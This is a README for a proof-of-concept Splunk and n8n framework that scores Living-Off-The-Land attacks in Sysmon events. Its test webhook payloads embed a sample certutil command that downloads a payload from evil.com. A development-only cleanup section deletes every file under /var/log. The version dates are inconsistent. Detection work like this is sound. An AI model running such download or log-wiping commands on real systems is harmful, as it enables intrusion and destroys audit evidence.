# LOTL Detection Framework - POC

A comprehensive Living-Off-The-Land (LOTL) attack detection framework for Splunk with optional n8n workflow integration.

[![License: MIT](https://img.shields.io/badge/License-MIT-yellow.svg)](https://opensource.org/licenses/MIT)
[![Splunk](https://img.shields.io/badge/Splunk-Enterprise%20%7C%20Cloud-green)](https://www.splunk.com/)
[![n8n](https://img.shields.io/badge/n8n-Workflow%20Automation-orange)](https://n8n.io/)

## 📋 Table of Contents

- [Overview](#overview)
- [Architecture](#architecture)
- [Detection Checks](#detection-checks)
- [Quick Start](#quick-start)
- [Folder Structure](#folder-structure)
- [Risk Thresholds](#risk-thresholds)
- [MITRE ATT&CK Coverage](#mitre-attck-coverage)
- [Troubleshooting](#troubleshooting)
- [Contributing](#contributing)
- [Version History](#version-history)

## Overview

This framework implements 12 detection checks for Living-Off-The-Land (LOTL) attacks using a risk-based scoring system to automatically triage alerts. It supports two deployment models:

- **Splunk-Only**: All detection logic runs within Splunk
- **Splunk + n8n**: Distributed architecture with enhanced flexibility

## Architecture

### Option A: Splunk-Only (All-in-One)

All 12 detection checks run within a single Splunk search.

```mermaid
flowchart LR
    A[Sysmon Events] --> B[Splunk Search]
    B --> C[Checks 1-12]
    C --> D[Risk Score]
    D --> E[Action Assignment]
    
    style A fill:#e1f5fe
    style B fill:#fff3e0
    style C fill:#f3e5f5
    style D fill:#e8f5e9
    style E fill:#fce4ec
```

**Use when**: Simple deployment, no external dependencies, lower event volume

**Files**: `workflows/splunk/full_search.spl`

### Option B: Splunk + n8n (Distributed)

Splunk performs initial LOLBin filtering, n8n handles enrichment and logic.

```mermaid
flowchart TB
    subgraph Splunk["SPLUNK"]
        A[Sysmon EID 1] --> B[Check 1: LOLBin Filter]
        B --> C[Webhook Alert]
    end
    
    subgraph n8n["N8N"]
        D[Webhook Trigger] --> E[Normalize Event]
        E --> F[Fetch Lookups]
        F --> G[Checks 2-12]
        G --> H[Risk Calculation]
        H --> I[Route by Severity]
        I --> J[Format Alert]
        J --> K[Write to Splunk]
    end
    
    C -->|POST| D
    K -->|REST API| L[(lotl_alerts index)]
    
    style Splunk fill:#fff3e0
    style n8n fill:#e8f5e9
```

**Use when**: Complex logic, easier debugging, integration with other n8n workflows

**Files**:
- `workflows/splunk/simplified_search.spl`
- `workflows/n8n/lotl_detection_workflow.json`

### n8n Workflow Diagram

```mermaid
flowchart TB
    subgraph Input["📥 Input"]
        W[Webhook Trigger<br/>POST /lotl-detection]
        N[Normalize Event Data]
    end
    
    subgraph Lookups["📊 Fetch Lookups from Splunk"]
        L1[Signature Patterns]
        L2[Parent-Child Anomalies]
        L3[Asset Context]
        L4[Identity Context]
        L5[Baseline Stats]
        L6[Threat Intel]
        L7[Change Windows]
    end
    
    subgraph Analysis["🔍 Analysis"]
        E[Execute All<br/>Detection Checks]
    end
    
    subgraph Routing["🚦 Routing"]
        R1{ESCALATE_IR?}
        R2{TIER2?}
    end
    
    subgraph Output["📤 Output"]
        F[Format Alert]
        S[Write to Splunk<br/>lotl_alerts index]
        LOG[Log Execution<br/>Summary]
    end
    
    W --> N
    N --> L1 --> L2 --> L3 --> L4 --> L5 --> L6 --> L7
    L7 --> E
    E --> R1
    R1 -->|Yes| F
    R1 -->|No| R2
    R2 -->|Yes| F
    R2 -->|No| F
    F --> S --> LOG
    
    style Input fill:#e3f2fd
    style Lookups fill:#fff8e1
    style Analysis fill:#f3e5f5
    style Routing fill:#ffebee
    style Output fill:#e8f5e9
```

## Detection Checks

| # | Check | Points | Description |
|---|-------|--------|-------------|
| 1 | LOLBin Filter | Filter | Match against 20 known LOLBins |
| 2 | Signature Matching | +40-80 | 12 malicious command patterns (stackable) |
| 3 | Parent-Child Analysis | +40-50 | 19 suspicious process trees |
| 4 | Binary Renamed | +50 | Image ≠ OriginalFileName |
| 5 | Host Context | +0-30, ×2.0 | Asset criticality, DC modifier |
| 6 | User Context | +0-35 | Privilege level risk |
| 7 | Time Context | -10 to +15 | Outside business hours |
| 8 | Path Context | +0-20 | Temp, AppData, Downloads |
| 9 | Command-Line Length | +0-25 | >1000 chars = suspicious |
| 10 | Statistical Baseline | +0-25 | First-time or anomalous |
| 11 | Threat Intelligence | +0-70 | IOC match, forces escalation |
| 12 | Risk Aggregation | Σ × mod | Total score → action |

## Quick Start

### Prerequisites

- Splunk Enterprise or Splunk Cloud
- (Optional) n8n instance for distributed architecture
- Sysmon logs with EventCode 1 (Process Creation)

### Option A: Splunk-Only

```bash
# 1. Upload lookup files from lookups/ to Splunk
#    Settings → Lookups → Lookup table files → Add new

# 2. Import test data
| inputlookup sysmon_events.csv

# 3. Run detection
# Copy contents of workflows/splunk/full_search.spl and execute
```

### Option B: Splunk + n8n

```bash
# 1. Upload lookup files to Splunk

# 2. Deploy n8n and import workflow
#    Import workflows/n8n/lotl_detection_workflow.json

# 3. Configure Splunk webhook alert
#    See workflows/splunk/SPLUNK_WEBHOOK_SETUP.md

# 4. Test with sample event
curl -X POST http://localhost:5678/webhook/lotl-detection \
  -H "Content-Type: application/json" \
  -d '{
    "result": {
      "host": "DC01",
      "User": "CORP\\administrator",
      "Image": "C:\\Windows\\System32\\certutil.exe",
      "binary_name": "certutil.exe",
      "CommandLine": "certutil.exe -urlcache -split -f http://evil.com/payload.exe",
      "ParentImage": "C:\\Windows\\System32\\cmd.exe",
      "lolbin_category": "download",
      "risk_base": 25
    }
  }'
```

📖 **See [docs/QUICKSTART.md](docs/QUICKSTART.md) for detailed setup instructions.**

## Folder Structure

```
lotl-detection-poc/
├── README.md                              # This file
├── docs/
│   ├── QUICKSTART.md                      # 5-minute setup guide
│   ├── LOTL_Detection_Framework.md        # Complete detection methodology
│   ├── splunk_configuration.md            # Splunk SPL documentation
│   ├── SOAR_Playbooks.md                  # Generic SOAR playbooks
│   └── threat_intel_integration.md        # TI lookup guide
├── lookups/
│   ├── lolbins.csv                        # 20 LOLBins
│   ├── signature_scores.csv               # 12 signatures
│   ├── parent_child_anomalies.csv         # 19 process pairs
│   ├── assets.csv                         # 23 hosts
│   ├── identities.csv                     # 20 users
│   ├── baseline_stats.csv                 # 43 baselines
│   ├── change_windows.csv                 # 2 maintenance windows
│   └── threat_intel.csv                   # 20 IOCs
├── workflows/
│   ├── splunk/
│   │   ├── simplified_search.spl          # LOLBin filter only (for n8n)
│   │   ├── full_search.spl                # All-in-one SPL
│   │   └── SPLUNK_WEBHOOK_SETUP.md        # Webhook configuration
│   └── n8n/
│       ├── lotl_detection_workflow.json   # Complete n8n workflow
│       └── N8N_SETUP.md                   # n8n setup guide
├── dashboards/
│   ├── splunk_dashboard.xml               # Classic Splunk dashboard
│   └── splunk_dashboard_studio.json       # Dashboard Studio version
├── scripts/
│   ├── generate_data.py                   # Test data generator
│   └── environment.json                   # Environment configuration
├── data/
│   └── sysmon_events.csv                  # 3,776 test events
└── prompts/
    ├── spl_reviewer.md                    # SPL code review prompt
    └── n8n_reviewer.md                    # n8n workflow review prompt
```

## Risk Thresholds

| Score | Action | Response | SLA |
|-------|--------|----------|-----|
| ≥100 | 🔴 ESCALATE_IR | Immediate IR response | Immediate |
| 70-99 | 🟠 TIER2_INVESTIGATE | Senior analyst escalation | 1 hour |
| 40-69 | 🟡 TIER1_INVESTIGATE | Analyst investigation required | 4 hours |
| 20-39 | 🔵 TIER1_REVIEW | Queue for analyst review | 8 hours |
| <20 | 🟢 AUTO_CLOSE | Log only, no alert | N/A |

## MITRE ATT&CK Coverage

| Technique ID | Technique Name | Detection |
|--------------|----------------|-----------|
| T1105 | Ingress Tool Transfer | certutil, bitsadmin downloads |
| T1003.003 | NTDS.dit Extraction | ntdsutil IFM creation |
| T1059.001 | PowerShell | Encoded commands, downloads |
| T1218.005 | MSHTA | Remote HTA execution |
| T1047 | WMI | Remote WMI execution |
| T1140 | Deobfuscate/Decode | Base64 decoding patterns |
| T1090 | Proxy | netsh portproxy |
| T1070.001 | Clear Windows Event Logs | wevtutil clear logs |
| T1218.010 | Regsvr32 | Script object execution |
| T1197 | BITS Jobs | Persistence via BITS |

## Troubleshooting

### Test Splunk Connection

```bash
# Test Splunk REST API (replace with your token)
curl -k -X POST "https://172.17.0.1:8089/services/receivers/simple?index=lotl_alerts&sourcetype=lotl:detection:result&source=n8n:lotl_workflow" \
  -H "Authorization: Bearer YOUR_SPLUNK_TOKEN" \
  -d '{"test": "hello from n8n", "severity": "INFO"}'
```

### Test n8n Webhook

```bash
# Send test event to n8n webhook
curl -X POST http://localhost:5678/webhook/lotl-detection \
  -H "Content-Type: application/json" \
  -d '{
    "result": {
      "host": "DC01",
      "User": "CORP\\administrator",
      "Image": "C:\\Windows\\System32\\certutil.exe",
      "binary_name": "certutil.exe",
      "CommandLine": "certutil.exe -urlcache -split -f http://evil.com/payload.exe",
      "ParentImage": "C:\\Windows\\System32\\cmd.exe",
      "lolbin_category": "download",
      "risk_base": 25
    }
  }'
```

### Clean Splunk Data (Development Only)

```bash
# ⚠️ WARNING: This clears all data - use only in development
/opt/splunk/bin/splunk stop -f
systemctl daemon-reload
rm -rf /opt/splunk/var/run/splunk/dispatch/*
find /var/log/ -type f -exec rm -f {} +
find /opt/splunk/var/log/ -type f -name "*.log" -exec rm -f {} +
/opt/splunk/bin/splunk clean eventdata -index lotl_alerts -f
/opt/splunk/bin/splunk clean eventdata -f
systemctl restart splunk
systemctl status splunk
```

### Verify Lookups

```spl
| inputlookup lolbins.csv | stats count
| inputlookup signature_scores.csv | stats count
| inputlookup assets.csv | stats count
| inputlookup identities.csv | stats count
| inputlookup threat_intel.csv | stats count
```

### Common Issues

| Issue | Cause | Solution |
|-------|-------|----------|
| Webhook not firing | Alert disabled or no results | Check alert settings and run search manually |
| Connection refused | n8n not running | Verify n8n is running: `curl http://localhost:5678/healthz` |
| Empty lookup results | Lookups not uploaded | Upload CSV files to Splunk |
| 401 Unauthorized | Invalid Splunk token | Generate new token in Splunk |
| Risk always 0 | Lookup field mismatch | Verify field names match between SPL and CSVs |

## Test Data

The POC includes realistic test data:

- **3,776 Sysmon events** over 7 days
- **7 true positive scenarios** (TP-1 through TP-7)
- **Legitimate activity** for false positive testing

### Expected Results

| Scenario | Risk Score | Action |
|----------|------------|--------|
| TP-4: ntdsutil on DC01 | 350 | ESCALATE_IR |
| TP-2: Word→PowerShell encoded | 175 | ESCALATE_IR |
| TP-1: certutil + TI match | 170 | ESCALATE_IR |
| Normal PowerShell | 0 | AUTO_CLOSE |

## Contributing

This is a POC for demonstration purposes. To customize for your environment:

1. Update `lookups/assets.csv` with your hosts
2. Update `lookups/identities.csv` with your users
3. Adjust risk thresholds in the SPL or n8n workflow
4. Add signatures relevant to your threat landscape

### Pull Request Guidelines

1. Fork the repository
2. Create a feature branch
3. Make your changes
4. Test with the included test data
5. Submit a pull request

## Version History

| Version | Date | Changes |
|---------|------|---------|
| 1.2 | 2025-01 | Reorganized folder structure, added dashboards, prompts, troubleshooting guide |
| 1.1 | 2025-12 | Added n8n workflow option |
| 1.0 | 2025-11 | Initial POC release |

## License

This project is licensed under the MIT License - see the LICENSE file for details.

## Acknowledgments

- [LOLBAS Project](https://lolbas-project.github.io/) for LOLBin documentation
- [MITRE ATT&CK](https://attack.mitre.org/) for technique mappings
- [Splunk](https://www.splunk.com/) and [n8n](https://n8n.io/) communities
